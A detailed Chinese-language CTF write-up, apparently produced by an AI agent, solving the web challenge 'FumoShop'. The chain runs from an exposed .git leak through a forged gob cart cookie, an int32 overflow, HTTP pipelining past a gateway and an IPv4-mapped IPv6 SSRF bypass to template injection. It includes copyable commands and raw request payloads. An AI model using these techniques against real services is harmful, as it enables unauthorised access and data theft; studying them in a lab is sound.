# SUSCTF@2026 正赛 267 «FumoShop»（Web/Hard 800）完整题解

- 题面：`exp/seusus-ctf/chal/9/267-FumoShop/题面.md`（幻想郷雑貨帖 · ふもふも FUMOSHOP）
- 容器：HTTP，对外 **8080**；`gate`/`edge`/`payd`/`renderd` **四进程合单镜像**
- flag：**`susctf{FUm05hop554046ea2de0f}`**（⚠ 前缀小写 `susctf{`）
- 实耗：拿到槽位后 **~12 分钟**（约 25 个请求）；三次线上复跑一致

## 0. 一句话

`edge` 把 `/.git/` 当静态目录挂了出去 ⇒ 用 `git index + loose objects` 拉回**全部 Go 源码**；
读源码发现 `/api/checkout` 的 `switch v.(type)` 里 **`TrustedCart` 分支不验 MAC 也不查限购** ⇒
用题目自己的 `shared` 包伪造胶囊，`price(100000000) × qty(22)` 发生 **int32 溢出**变负数、绕过余额检查，
换来一张**真签名 receipt**（`Notify` 字段我方控制）⇒
`gate` 只对**精确路径 `/pay`** 才转发给 `payd` ⇒ 首行 `POST /pay` + 紧跟 `GET /pay/flag?receipt=…` 的
**HTTP 流水线**把第二条请求偷渡进 payd ⇒ payd 的 SSRF 闸门用 **`http://[::ffff:127.0.0.1]:9099/…`**（IPv4-mapped IPv6）
绕过 `netip` 回环拦截，打到 `renderd` 的 **Go text/template SSTI** `{{.Product.Seal}}` ⇒ flag。

## 1. 服务结构（读源码后确认）

| 进程 | 监听（默认） | 职责 | 关键代码 |
|---|---|---|---|
| `gate` | `0.0.0.0:8080`（对外） | 裸 TCP 反代：**只取请求行**，`if path == "/pay"` → payd，其余 → edge | `gate/main.go:53,70-72` |
| `edge` | 内部 | 商城业务（商品/购物车/结账/订单）+ 静态文件 | `edge/main.go` |
| `payd` | `127.0.0.1:9090` | `/pay`（结算回执）、`/pay/flag`（**取 flag 的正门**，带 SSRF 闸门） | `payd/main.go:32-33,50-99` |
| `renderd` | `127.0.0.1:9099` | `GET /render?desc=<template>` → Go `text/template`，数据里含 `Product.Seal = 读 /flag` | `renderd/main.go:33,36-51` |

业务接口只有 5 个：`/api/products`、`/api/cart/sync`、`/api/cart`、`/api/checkout`、`/api/orders`。
购物车用 **cookie `fumo_cart` = base64(gob 序列化 + HMAC-SHA256 前 16B)** 承载（`shared.EncodeCapsule`）。

关键数据：限定款 `nui197 古明地恋 price=100000000 isFlag=true`，`config: balance=5000, qtyClamp=5`。

## 2. 漏洞：四段链（每段都在源码里可指认）

### ① `/.git/` 静态挂载 → 全量源码泄漏（题面的「封印」）
```go
// edge/main.go:76-80
fs := http.FileServer(http.Dir(assets))   // assets 默认 /srv/edge/assets
http.Handle("/img/", fs)
http.Handle("/static/", fs)
http.Handle("/.git/", fs)                 // ★ 封印本体
```
- **只挂 `.git/`，不挂工作树** —— 直接请求 `/gate/main.go`、`/go.mod` 一律 404（实测 7 个文件名全 404）。
- 恢复顺序：`/.git/HEAD`（确认真仓库）→ `/.git/config` → **`/.git/index`（一个 767B 的请求给出全部文件名+blob sha+大小）**
  → 按 sha 拉 `/.git/objects/xx/yyyy…` → **zlib 解压**、跳过 `blob <len>\0` 头。
- index v2 解析：从 offset 12 起，每项 62B 头 + name + NUL 补齐到 8 的倍数；`sha` 在 `+40..+60`，`name` 在 `+62`。
- 7 个文件：`gate/main.go`(1643) `edge/main.go`(8856) `payd/main.go`(2861) `renderd/main.go`(1193)
  `shared/shared.go`(2608) `products.json`(14259) `go.mod`(25)。

### ② `TrustedCart` 分支不验签（签名绕过）
```go
// edge/main.go:266-284
switch cart := v.(type) {
case shared.Cart:                       // 正常路径：验 MAC + 逐条查限购
    if !shared.CapsuleMacValid(caps) { …return }
    for _, ln := range cart.Lines { if ln.Qty <= 0 || ln.Qty > cat.Config.QtyClamp { …return } }
    lines = cart.Lines
case shared.TrustedCart:                // ★★ 什么都不验
    lines = cart.Lines
}
```
`v`（以及 cookie）完全由客户端提供 ⇒ 我方直接构造 `TrustedCart` 即可，**MAC 根本不需要有效**。
两个 struct 字段一模一样（`Lines []Line`），gob 对 **interface 值**会带上具体类型名，所以类型是可控的。

### ③ 金额 int32 溢出 → 余额检查被绕过 + 拿到真签名 receipt
```go
// edge/main.go:168
amt := p.Price * ln.Qty        // 两者都是 int32
// edge/main.go:300
if int64(total) > s.balance { …余额不足… }
```
`100000000 × 22 = 2 200 000 000 > 2^31−1` ⇒ 回绕成 **−2094967296** ⇒ `total` 为负 ⇒ 余额检查通过。
随后 `hasFlag` 分支签发 receipt，`Notify = lines[0].Callback`（**我方完全控制**）：
```go
// edge/main.go:305-313
if hasFlag {
    notify := lines[0].Callback
    rc := shared.Receipt{Order: oid, SKU: cat.Config.FlagSku, Paid: 1, Notify: notify}
    c2, _ := shared.EncodeCapsule(rc)          // ← 真签名！
```
注意 `itemize` 会挡 `Qty <= 0`，所以必须走「大正数溢出」而不是传负数。

### ④ 边界穿透：网关精确路由 + HTTP 流水线 + netip 回环绕过
```go
// gate/main.go:53-56,69-84  —— 只解析第一行，然后把剩余字节整段转发
path := fields[1]                     // 只切请求行
if path == "/pay" { upstream = upstreamPayd } else { upstream = upstreamEdge }
up.Write(head.Bytes())                // 只写「首块头」
go io.Copy(up, br)                    // ★ 剩下所有字节原样灌给上游
```
- `GET /pay/flag` 从 8080 进不来（被转给 edge → 404）；但**流水线**可以：
  首行 `POST /pay` 命中精确匹配 → 连接被转给 payd；紧跟的第二条请求在 gate 眼里只是"剩下的字节"，
  被 `io.Copy` 送到同一上游连接；payd 的 Go `http.Server` 把它当**同连接的下一个请求**处理 → 命中 `/pay/flag`。
- payd 的闸门：
```go
// payd/main.go:79-86
host := u.Hostname()
addr, err := netip.ParseAddr(host)                    // 必须是 IP 字面量
if addr.IsLoopback() || addr.IsPrivate() || addr.IsLinkLocalUnicast() || addr.IsUnspecified() { blocked }
```
  **`http://127.0.0.1:9099/…` 被拦；`http://[::ffff:127.0.0.1]:9099/…` 放行** ——
  `netip.Addr` 对 4-in-6 形式不做 `Unmap()`，这些谓词只看原生 v4/v6 段 ⇒ 4-in-6 既不算 v4 回环、也不落在 v6 `::1`。
- 打到 `renderd`：`/render?desc=%7B%7B.Product.Seal%7D%7D` → `{{.Product.Seal}}` = `/flag` 内容 → payd 原样回传。

## 3. 利用（可照抄）

```powershell
# 0) 起隧道（本地端口 18267）；本机无 pwsh，用 powershell
Remove-Item Env:HTTPS_PROXY,Env:HTTP_PROXY,Env:https_proxy,Env:http_proxy,Env:NODE_USE_ENV_PROXY,Env:NO_PROXY,Env:no_proxy -ErrorAction SilentlyContinue

# 1) 源码：拉 index → 解析出 7 个文件名+sha → 逐个拉 loose object（zlib 解出源码）
python fumo.py --base http://127.0.0.1:18267 req GET /.git/index --out raw\git_index.bin
python - <<'PY'   # 解析（v2：offset 12 起，62B 头 + name，补齐 8 的倍数；sha 在 +40..+60）
PY

# 2) 伪造胶囊：复用题目自己的 shared 包（本机有 Go 1.27）
#    forge/{go.mod(module fumoshop), shared/shared.go(题目原文), main.go(20 行)}
go build -o forge.exe .        # GOPROXY=off 即可，无外部依赖
$caps = .\forge.exe "http://[::ffff:127.0.0.1]:9099/render?desc=%7B%7B.Product.Seal%7D%7D" 22

# 3) 结账 → 拿 receipt（TrustedCart 不验 MAC；qty=22 让 int32 溢出为负）
python exploit267.py checkout $caps
python exploit267.py pod (Get-Content raw\receipt.b64 -Raw).Trim()   # 流水线打 /pay/flag
```

`pod` 实际发送的**原始字节**（这是全题的关键，必须裸 TCP 才发得出）：
```http
POST /pay HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nContent-Length: 0\r\n\r\n
GET /pay/flag?receipt=<urlencoded b64> HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nConnection: close\r\n\r\n
```

裸 TCP-over-WS 桥 `raw267.mjs`（30 行，Node 24 自带 `WebSocket`，零依赖）：
读原始字节 → `ws.send` → 收齐写文件。**官方 `exp/mcp-browser/wsrx-httpd.mjs` 在这里不能用**
（它不转发自定义头 ⇒ Cookie 全丢；也不支持流水线）。

## 4. 必须知道的坑（都实测过）

1. **官方 HTTP 反代丢自定义头**：`wsrx-httpd.mjs:30-32` 只写 `Host`/`Connection: close`/`Content-Type`/`Content-Length`
   ⇒ 所有"头部矩阵"在真机上是**空跑**（假阴性）；Cookie 也全丢。要 Cookie/流水线/二进制体就自写裸桥。
2. **平台隧道 429 限流**：`probe --threads 8` 跑到 ~400 请求后成片
   `{"error":"tunnel: Unexpected server response: 429"}`，此后单发也 429，须停十几秒。
   ⇒ 隧道一律 **1–2 并发 + 串行人工探测**；大字典只在应用地图为空时才跑。
3. **隧道 ~1.4 s/请求**（每请求一条新 WS）⇒ 请求数要按预算花（本次全程只用了 ~25 个请求，因为先拿源码再动手）。
4. **`.git` 可读 ≠ 工作树可读**：只挂目录时按文件名猜（`/main.go` 等）必 404，必须走 index → objects。
5. **Windows PowerShell 5.1 脚本必须 UTF-8 with BOM**（中文注释会被 GBK 解码吞换行 → `Missing ')' in function parameter list`）；
   `Start-Process` 的**路径含空格必须自带引号**（否则 node 收到 `D:\AI\deepseek` → MODULE_NOT_FOUND）。
6. **不要手写 gob**：interface 值会带具体类型名（base64 里能直接看到 `fumoshop/shared.TrustedCart`），
   复用题目源码编译伪造器最稳。
7. **对照实验必须做**：把 `Notify` 换回 `http://127.0.0.1:9099/render?desc=HELLO` → 得到 `vendor confirm failed`，
   换 `[::ffff:…]` → 拿到渲染结果。两发请求就把「4-in-6 绕过」从推断变成实测。
8. **★ 提 flag 必须字节级双校验（本题真实事故）**：我第一版把 `hop` 看成了 `shop`，
   报给主控的 flag 多了一个字符（30 字符 vs 实际 29），平台判错。铁证就在响应头里：
   `Content-Length: 29`，而 `30 ≠ 29`。**正确做法**：
   ```python
   body = resp.split(b"\r\n\r\n", 1)[1]              # 拿字节，不要 decode 后凭眼看
   assert len(body) == int(header_Content_Length)    # ① 长度自校验
   print(body.hex())                                 # ② hexdump 逐字节核对
   ```
   本题正确值 `susctf{FUm05hop554046ea2de0f}` 的 hex：
   `7375736374667b46556d3035686f70353534303436656132646530667d`
   （注意 `68 6f 70` = `hop`，`73` 只出现在开头 `susctf` 里）。
   脚本已固化为 `exp/seusus-ctf/267-FumoShop/extract_flag.py`（内置断言，可重跑）——
   **肉眼/正则从 HTTP 响应抄 flag 会静默改内容，别信眼睛。**

## 5. 结果与证据

三次线上独立复跑，flag 逐字一致（`raw/pod.resp.1.bin` / `.2.bin` / `.3.bin`，各 305B）：

```
HTTP/1.1 200 OK
Content-Length: 32

{"ok":true,"status":"fulfilled"}HTTP/1.1 200 OK
Content-Length: 29
Connection: close

susctf{FUm05hop554046ea2de0f}
```

- `raw/pod.resp.1.bin` = qty=22 新胶囊 · `raw/pod.resp.2.bin` = qty=30 新胶囊 · `raw/pod.resp.3.bin` = 同 receipt 复用
- 对照：`raw/pod.control_blocked.bin`（Notify 用普通 `127.0.0.1`）→ `vendor confirm failed`
- 关键中间证据：`raw/checkout.resp.bin` 里 `"qty":22,"amount":-2094967296 … "total":-2094967296` +
  `"receipt":"Gn8DAQEHcGF5bG9hZAH/gAAB…"`
- **字节级双校验**（`python extract_flag.py`，内含 `len(body) == Content-Length` 断言）：
  ```
  status=200  Content-Length=29  body=29B  LENGTH_MATCH=True
  hex : 7375736374667b46556d3035686f70353534303436656132646530667d
  text: 'susctf{FUm05hop554046ea2de0f}'
  [OK] 所有文件一致，唯一 flag（29 字符）: susctf{FUm05hop554046ea2de0f}
  ```
  输出存 `raw/FLAG-EVIDENCE.txt`
- 源码证据：`raw/git_index.bin`（7 条目）+ `raw/src/*.go`
- 未提交（由用户/主控提交）；容器已释放

## 6. 教训

- **Hard 题别一上来打业务逻辑**：本题 5 个接口全无越权，真正的入口是**静态目录挂载**。
  「先建全图」里 `/robots.txt`、`/.git/HEAD`、`/static/` 这类**低成本的 3 个请求**决定了后面全部路线。
- **拿到源码后要"逐门问它真的存在吗"**：`Cart` 分支有 MAC + 限购两道门，`TrustedCart` 分支一道都没有 ——
  这类「同形 struct、分支间校验强度不一致」是多态反序列化题的通用命门。
- **网关的边界不在路径规范化**：本题 `//pay`、`/./pay`、`%2e`、`;`、尾点、大写**全部**被精确比较挡住；
  真正的差分是**谁解析请求行**（gate 只读第一行 vs Go 读整条连接）⇒ 武器应该是**流水线/走私**，不是编码变形。
  下次遇到"网关按路径路由/鉴权"的题，先看是比较还是前缀匹配，再选武器。
- **Go 服务里 `netip` 的 SSRF 闸门有天然短板**：4-in-6 形式（`[::ffff:127.0.0.1]`）绕过回环/内网判定。
  这是可跨题复用的硬货，见到 `netip.ParseAddr` + `IsLoopback/IsPrivate` 就直接试。
- **溢出要用"大正数"而不是负数**：代码往往挡了 `<= 0`，但没挡乘法回绕。
- 题面形容词常常就是源码变量名：**「封印」= `Seal` 字段 = `/flag`**，同时也是 `/.git/` 那层"封"。
